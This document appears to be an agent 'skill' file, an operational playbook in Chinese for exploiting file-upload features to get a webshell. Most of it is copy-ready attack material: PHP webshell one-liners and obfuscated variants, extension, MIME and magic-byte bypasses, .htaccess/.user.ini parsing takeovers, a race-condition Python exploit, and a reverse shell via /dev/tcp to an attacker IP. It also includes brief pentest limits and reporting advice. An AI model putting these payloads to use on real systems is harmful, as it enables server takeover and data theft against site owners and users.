---
name: file-upload-playbook
description: "文件上传实战手册：从找上传点到拿 webshell。含类型检测逐层绕过、魔数伪装、解析漏洞（Apache/Nginx/IIS/PHP）、条件竞争、无回显利用、判定树和常见坑。每种绕过给可直接复制的 payload 和构造命令。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — 上传点出洞率高，但 80% 的人卡在"传上去了但不知道在哪、能不能解析"。

# 文件上传 — 操作手册

## 用在哪

任何接收文件的功能：头像、附件、导入、插件、主题包、日志上传。

目标：传上去 → 能访问 → 能执行。

**不适用**：文件直接存对象存储（OSS/S3）且域名分离、只返回签名 URL——这种要测的是存储桶 ACL，不是解析。

## 0. 前置

```bash
mkdir -p upload/{payloads,evidence}
```

准备：
- 一个正常文件（正常上传基线）
- 一个 webshell（按目标语言）
- Burp 拦包

基线先跑通：

```bash
curl -s -F "file=@normal.jpg" https://t/api/upload -H "Authorization: Bearer $TOKEN"
# 记下返回的 URL/路径
```

## 1. 找上传点

| 功能 | 常见路径 |
|---|---|
| 头像/图片 | `/api/user/avatar` `/upload/image` |
| 附件 | `/api/upload` `/api/file` |
| 富文本编辑器 | `/api/editor/upload`（kindeditor/ueditor 有已知洞） |
| 导入 | `/api/import`（xlsx/csv，测 CSV 注入和 XXE） |
| 主题/插件 | `/api/theme/upload` `/api/plugin/install` |
| 文档转换 | `/api/convert`（可能落到临时目录） |

富文本编辑器的默认接口（常被遗忘）：

```
/ueditor/php/controller.php?action=uploadfile
/kindeditor/php/upload_json.php
/ueditor/net/controller.ashx
```

## 2. 确认上传能访问

传上去不等于能访问。三步：

```bash
# 1. 上传，拿返回路径
resp=$(curl -s -F "file=@test.txt" https://t/api/upload -H "Authorization: Bearer $TOKEN")
echo $resp | jq .
# 典型返回: {"url":"/uploads/2026/12/abc123.txt"} 或 {"path":"abc123.txt"}

# 2. 拼成可访问 URL
curl -sI https://t/uploads/2026/12/abc123.txt

# 3. 内容是否原样
curl -s https://t/uploads/2026/12/abc123.txt
```

三种结果：

| 结果 | 含义 | 下一步 |
|---|---|---|
| 200 + 原内容 | 可直接访问 | 测解析 |
| 302 到下载接口 | 走下载器（`Content-Disposition: attachment`） | 测解析漏洞和路径穿越 |
| 403/404 | 目录不可直接访问 | 测路径穿越，或找静态域名 |

**注意**：下载器返回 `attachment` 时，即使访问 URL 也不会执行 PHP（浏览器下载而非服务端解析）。要找到真正落在 web 目录的那个路径。

## 3. 绕过类型检测

按检测层从浅到深绕过，命中即停。

### 3.1 前端校验（改包即可）

F12 看 `accept` 和 JS 里的 `checkFile`。直接改：

```bash
curl -s -F "file=@shell.php;type=image/jpeg" https://t/api/upload
```

`;type=image/jpeg` 改的是 multipart 里的 Content-Type。

### 3.2 扩展名黑名单

| 绕过 | 例子 | 适用 |
|---|---|---|
| 大小写 | `shell.PHP` `.Php` | 多数 |
| 双扩展名 | `shell.php.jpg` `.php5` `.phtml` | 看解析配置 |
| 特殊后缀 | `.php3` `.php4` `.php5` `.pht` `.phar` | PHP |
| 空格/点 | `shell.php ` `shell.php.` | Windows |
| 分号 | `shell.php;.jpg` | IIS 6 |
| 冒号 | `shell.php:.jpg` | Windows ADS |
| 编码 | `shell%2ephp` `shell.php%00.jpg` | 老版本 |
| 换行 | `shell.php%0a.jpg` | 部分 WAF |

```bash
# 逐个试
for ext in php PHP php5 phtml php.jpg php%00.jpg php:.jpg php%20; do
  echo -n "$ext -> "
  curl -s -F "file=@shell.$ext" https://t/api/upload | head -c 100
  echo
done
```

### 3.3 MIME 检测

后端读 `Content-Type`，改成白名单里的：

```bash
curl -s -F "file=@shell.php;type=image/gif" https://t/api/upload
curl -s -F "file=@shell.php;type=image/png" https://t/api/upload
```

### 3.4 魔数检测（文件头）

后端读文件头前几字节。加伪造头：

```bash
# GIF 头
printf 'GIF89a;' > shell.gif.php
cat shell.php >> shell.gif.php

# 或
(printf 'GIF89a'; cat shell.php) > shell.gif.php

# JPEG 头
(printf '\xff\xd8\xff\xe0'; cat shell.php) > shell.jpg.php

# PNG 头
(printf '\x89PNG\r\n\x1a\n'; cat shell.php) > shell.png.php
```

PHP 的 `getimagesize()` 能被 GIF 头骗过。

### 3.5 二次渲染（图片处理库）

很多应用会用 GD/ImageMagick 重新生成图片。这时 payload 会被破坏。

绕过：在渲染后仍保留的位置插 payload（如 GIF 的注释段），或找不重新渲染的接口。

```bash
# 用 exiftool 把 payload 塞进 EXIF
exiftool -Comment='<?php system($_GET[0]);?>' shell.jpg
# 上传后访问时，如果有本地文件包含，能把 EXIF 当 PHP 读
```

### 3.6 内容检测（杀软/WAF）

```bash
# PHP 短标签 + 无关键字
<?=`$_GET[0]`;?>

# 拆分
<?php $a='sys'.'tem'; $a($_GET[0]); ?>

# base64
<?php eval(base64_decode($_GET[0])); ?>

# 动态函数
<?php $_GET[0]($_GET[1]); ?>
```

## 4. 解析漏洞（传什么都行，靠配置）

### 4.1 Apache 多后缀

`AddHandler application/x-httpd-php .php` 存在时，从右往左找，遇到认识的才停：

```
shell.php.jpg     → 先找 .jpg（不认识），再找 .php（认识）→ 当 PHP 执行
shell.php.xxx     → 同上
```

所以传 `shell.php.jpg` 可能直接执行。测法：传 `shell.php.jpg`，访问，看是否执行 PHP。

### 4.2 Nginx 解析漏洞

配置 `fastcgi_pass` 用 `SCRIPT_FILENAME $document_root$fastcgi_script_name` 且 `cgi.fix_pathinfo=1` 时：

```
/uploads/shell.jpg/x.php   → Nginx 把 shell.jpg 交给 PHP，PHP 因 fix_pathinfo 执行它
```

测法：传 `shell.jpg`（内容为 PHP），访问 `/uploads/shell.jpg/x.php`。

### 4.3 IIS 6 分号

```
shell.asp;.jpg   → IIS 6 截断到分号，当 .asp 执行
shell.asp/xx.jpg → 目录名截断
```

### 4.4 IIS 7+ FastCGI

`cgi.fix_pathinfo=1` 时同 Nginx：

```
shell.jpg/.php
```

### 4.5 .htaccess / .user.ini（Apache/FPM）

如果不能传 PHP，先传配置让它解析任意后缀：

```bash
# .htaccess（Apache）
cat > .htaccess <<'EOF'
AddType application/x-httpd-php .jpg
EOF
# 上传 .htaccess 后，再传 shell.jpg 就会被当 PHP

# .user.ini（PHP-FPM）
cat > .user.ini <<'EOF'
auto_prepend_file=shell.jpg
EOF
```

`.user.ini` 需要等 5 分钟（默认 `user_ini.cache_ttl`）才生效，或触发一次请求重建。

## 5. 条件竞争（传上去就被删）

逻辑：先上传到临时目录 → 校验 → 不合格删除 → 合格的移到正式目录。

在校验和删除之间的窗口内访问，就能执行。

```python
import threading, requests, time

URL = "https://t/api/upload"
SHELL = "<?php system($_GET[0]);?>"
HOST = "https://t"

def upload():
    while True:
        requests.post(URL, files={"file": ("s.php", SHELL, "image/jpeg")},
                      headers={"Authorization": "Bearer " + TOKEN})

def visit():
    while True:
        try:
            r = requests.get(f"{HOST}/uploads/s.php?0=id", timeout=2)
            if "uid=" in r.text:
                print("[HIT]", r.text)
                break
        except Exception:
            pass

for _ in range(20):
    threading.Thread(target=upload, daemon=True).start()
for _ in range(20):
    threading.Thread(target=visit, daemon=True).start()
time.sleep(60)
```

关键：上传循环的频率要高于删除频率，访问 URL 要精确（先用返回的 path 确认）。

## 6. 无回显利用

上传成功但访问不到（存到非 web 目录、或返回随机名）：

- **配合 LFI**：如果目标有文件包含，上传到已知路径再包含
- **配合 SSRF**：上传到本地，用 SSRF 读
- **路径穿越**：文件名里带 `../` 写到 web 目录

```bash
# 路径穿越文件名
curl -s -F "file=@shell.php;filename=../../web/shell.php" https://t/api/upload
```

有些框架会过滤 `../`，试编码：`..%2f` `....//` `..%5c`。

## 7. 拿到 webshell 后

```bash
# 验证执行
curl -s "https://t/uploads/s.php?0=id"
# uid=33(www-data) gid=33(www-data) ...

# 看能不能出网
curl -s "https://t/uploads/s.php?0=curl+http://MYIP:8000/x"
# 自己服务器收到请求 = 能出网，可以反弹 shell

# 反弹
curl -s "https://t/uploads/s.php?0=bash+-c+'bash+-i+>%26/dev/tcp/MYIP/4444+0>%261'"
# 本地 nc -lvnp 4444
```

## 8. 判定树

```
能上传吗？
├─ 能 → 传上去的 URL 能访问吗？
│        ├─ 能 → 测解析（第 4 节）
│        │        ├─ 执行 → 拿 shell
│        │        └─ 不执行 → 找解析漏洞 / 换后缀
│        └─ 不能 → 路径穿越 / 配合 LFI
└─ 不能 → 卡在哪个检测？
          ├─ 前端 → 改包
          ├─ 扩展名 → 第 3.2 节
          ├─ MIME → 改 Content-Type
          ├─ 魔数 → 加 GIF 头
          └─ 二次渲染 → 竞争上传 / EXIF 注入
```

## 9. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| 传上去 404 | 落在非 web 目录 | 找静态域名 / 路径穿越 |
| 访问是下载 | `Content-Disposition: attachment` | 服务端不解析，换点 |
| PHP 代码被当文本显示 | 后缀没被解析 | 测 .phtml/.php5/.htaccess |
| 图片被重新压缩 | GD/ImageMagick 二次渲染 | 竞争上传 / EXIF |
| 上传后文件名变了 | 服务端重命名 | 从响应/日志拿真实名，或测路径穿越 |
| .user.ini 不生效 | 缓存 5 分钟 | 等待或触发重建 |
| 大文件被限 | 大小限制 | 先测小文件，确认链路通再加大 |
| WAF 拦 php 内容 | 内容检测 | 拆分/编码/短标签 |

## 10. 收尾

报告要素：

1. **上传接口**：完整请求 + 字段名
2. **绕过方式**：具体是哪个检测被绕（前端/MIME/魔数/后缀）
3. **落地路径**：文件最终 URL
4. **证据**：`id` 命令输出截图
5. **影响**：能执行命令 = 服务器控制权

影响描述：

> `POST /api/upload` 仅校验 Content-Type，将 `Content-Type: image/jpeg` 的 `shell.php` 上传后保存为 `.php` 并落在 web 可访问目录 `/uploads/`，访问即执行。攻击者可上传 webshell 获取服务器 www-data 权限，进而读取数据库配置、横向内网。

## 边界

- 上传的 shell 用完删除，别留后门
- 不在生产环境做批量竞争上传（高并发会打爆服务）
- webshell 只做 `id`/`whoami` 验证，不下载业务数据
